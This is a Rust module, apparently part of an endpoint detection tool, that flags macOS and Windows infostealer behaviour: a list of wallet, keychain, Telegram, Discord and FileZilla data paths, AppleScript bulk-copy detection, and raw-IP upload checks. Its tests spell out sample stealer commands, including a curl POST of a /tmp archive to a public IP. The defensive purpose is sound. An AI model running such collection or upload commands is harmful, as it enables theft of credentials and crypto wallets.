//! 窃密木马的收集与回传（对标 AMOS / Atomic、Poseidon、Banshee、Cthulhu 等 macOS 窃密木马公开分析，
//! 以及 RedLine / Lumma 的收集目标清单）/ Infostealer collection and staging
//!
//! macOS 窃密木马几乎全靠 Shell 与 AppleScript 干活，命令行特征稳定：
//! - 拷贝 / 打包加密钱包、Telegram 会话、备忘录数据库、钥匙串、Discord 令牌、FileZilla 站点：高危；
//!   一条命令里同时动两类以上：严重
//! - AppleScript 让 Finder 批量复制桌面 / 文稿：高危（AMOS 的 FileGrabber）
//! - 把 /tmp 里的压缩包 POST 到裸 IP：高危（窃密回传）
//! - system_profiler 后 grep 虚拟机字样：中危（反分析）
//!
//! 浏览器密码库 / Cookie 由 `cred_theft` 负责，这里不重复。

use crate::domain::Severity;

use super::hit::{hit, Hit};

/// 收集目标（小写，`/` 与 `\` 两种写法都列）→ 类别
const TARGETS: &[(&str, &str)] = &[
    ("exodus/exodus.wallet", "钱包"),
    ("exodus\\exodus.wallet", "钱包"),
    ("electrum/wallets", "钱包"),
    ("electrum\\wallets", "钱包"),
    ("atomic/local storage", "钱包"),
    ("atomic\\local storage", "钱包"),
    ("ledger live", "钱包"),
    ("coinomi", "钱包"),
    ("wallet.dat", "钱包"),
    ("nkbihfbeogaeaoehlefnkodbefgpgknn", "钱包"),
    ("ejbalbakoplchlghecdalmeeeajnimhm", "钱包"),
    ("bfnaelmomeimhlpmgjnjophhpkkoljpa", "钱包"),
    ("telegram desktop/tdata", "Telegram"),
    ("telegram desktop\\tdata", "Telegram"),
    ("ru.keepcoder.telegram", "Telegram"),
    ("group.com.apple.notes", "备忘录"),
    ("notestore.sqlite", "备忘录"),
    ("keychains/login.keychain", "钥匙串"),
    ("login.keychain-db", "钥匙串"),
    ("discord/local storage/leveldb", "Discord"),
    ("discord\\local storage\\leveldb", "Discord"),
    ("filezilla/recentservers.xml", "FileZilla"),
    ("filezilla\\recentservers.xml", "FileZilla"),
    ("filezilla/sitemanager.xml", "FileZilla"),
    ("filezilla\\sitemanager.xml", "FileZilla"),
];

/// 拷贝 / 打包 / 读库动作
const VERBS: &[&str] = &[
    "cp ", "ditto", "rsync ", "tar ", "zip ", "7z ", "copy ", "xcopy", "robocopy", "copy-item", "compress-archive", "sqlite3", "duplicate",
];

/// 命令里有指向公网裸 IP 的网址
fn has_raw_ip_url(cmd_l: &str) -> bool {
    for scheme in ["http://", "https://"] {
        let mut rest = cmd_l;
        while let Some(i) = rest.find(scheme) {
            let host: String = rest[i + scheme.len()..].chars().take_while(|c| c.is_ascii_digit() || *c == '.').collect();
            let parts: Vec<&str> = host.split('.').collect();
            // 往局域网服务器传文件是正常开发场景，只认公网地址
            if parts.len() == 4 && crate::util::net::is_public_ip(&host) {
                return true;
            }
            rest = &rest[i + scheme.len()..];
        }
    }
    false
}

/// 判定命令行（已转小写）；`name` 为进程名（小写）
pub fn check(cmd_l: &str, name: &str) -> Option<Hit> {
    // Shell 转义空格（Telegram\ Desktop）还原成普通空格再匹配路径
    let unescaped = cmd_l.replace("\\ ", " ");
    let cmd_l = unescaped.as_str();
    let has = |s: &str| cmd_l.contains(s);
    let any = |list: &[&str]| list.iter().any(|s| cmd_l.contains(s));

    if any(VERBS) {
        let mut kinds: Vec<&str> = Vec::new();
        for (needle, kind) in TARGETS {
            if has(needle) && !kinds.contains(kind) {
                kinds.push(kind);
            }
        }
        match kinds.len() {
            0 => {}
            1 => return hit(Severity::High, "拷贝钱包 / 聊天 / 钥匙串等敏感数据", &["T1005", "T1555"]),
            _ => return hit(Severity::Critical, "批量收集钱包、聊天与钥匙串（窃密木马）", &["T1005", "T1555", "T1119"]),
        }
    }
    if has("tell application \"finder\"") && has("duplicate") && any(&["desktop", "documents"]) {
        return hit(Severity::High, "AppleScript 批量拷贝桌面 / 文稿文件（窃密木马）", &["T1005", "T1119", "T1059.002"]);
    }
    if (name == "curl" || has("curl ")) && any(&[" -f ", "--form", "--data-binary", "-t "]) && any(&["@/tmp/", "@/private/tmp/", "@/users/shared/", "@/var/tmp/"]) && has_raw_ip_url(cmd_l) {
        return hit(Severity::High, "把临时目录里的文件上传到裸 IP（窃密回传）", &["T1041"]);
    }
    if has("system_profiler") && has("grep") && any(&["qemu", "vmware", "virtualbox", "parallels", "vbox"]) {
        return hit(Severity::Medium, "探测虚拟机环境（窃密木马反分析）", &["T1497.001"]);
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sev(cmd: &str, name: &str) -> Option<Severity> {
        check(&cmd.to_ascii_lowercase(), name).map(|h| h.severity)
    }

    #[test]
    fn catches_stealer_tradecraft() {
        assert_eq!(sev("cp -r ~/Library/Application\\ Support/Exodus/exodus.wallet /tmp/x/", "cp"), Some(Severity::High));
        assert_eq!(
            sev("ditto -c -k ~/Library/Keychains/login.keychain-db ~/Library/Application\\ Support/Telegram\\ Desktop/tdata /tmp/o.zip", "ditto"),
            Some(Severity::Critical)
        );
        assert_eq!(
            sev(r#"osascript -e 'tell application "Finder" to duplicate (every file of folder "Desktop" of home whose name extension is in {"pdf","docx","txt"}) to folder "/tmp/f"'"#, "osascript"),
            Some(Severity::High)
        );
        assert_eq!(sev("curl -X POST -F file=@/tmp/out.zip http://45.61.0.10/joinsystem", "curl"), Some(Severity::High));
        assert_eq!(sev("sh -c system_profiler SPHardwareDataType | grep -i qemu", "sh"), Some(Severity::Medium));
        assert_eq!(sev(r#"copy-item "$env:APPDATA\Telegram Desktop\tdata" C:\Users\Public\t -Recurse"#, "powershell.exe"), Some(Severity::High));
    }

    #[test]
    fn ignores_normal_usage() {
        for (cmd, name) in [
            ("ls ~/Library/Application\\ Support/Exodus/exodus.wallet", "ls"),
            ("/Applications/Telegram.app/Contents/MacOS/Telegram", "telegram"),
            ("curl -F file=@/tmp/report.zip https://upload.example.com/api", "curl"),
            ("curl http://192.168.1.1/status", "curl"),
            ("system_profiler SPHardwareDataType", "system_profiler"),
            ("cp report.pdf ~/Desktop/", "cp"),
            (r#"osascript -e 'tell application "Finder" to open folder "Documents" of home'"#, "osascript"),
        ] {
            assert!(sev(cmd, name).is_none(), "误报: {cmd}");
        }
    }

    #[test]
    fn raw_ip_detection() {
        assert!(has_raw_ip_url("post http://45.61.0.10/x"));
        assert!(!has_raw_ip_url("http://127.0.0.1:8080/x"));
        assert!(!has_raw_ip_url("curl -f file=@/tmp/a.zip http://192.168.1.20/upload"));
        assert!(!has_raw_ip_url("http://172.20.0.5/x"));
        assert!(!has_raw_ip_url("https://1.2.3/x"));
        assert!(!has_raw_ip_url("https://example.com/1.2.3.4"));
    }
}
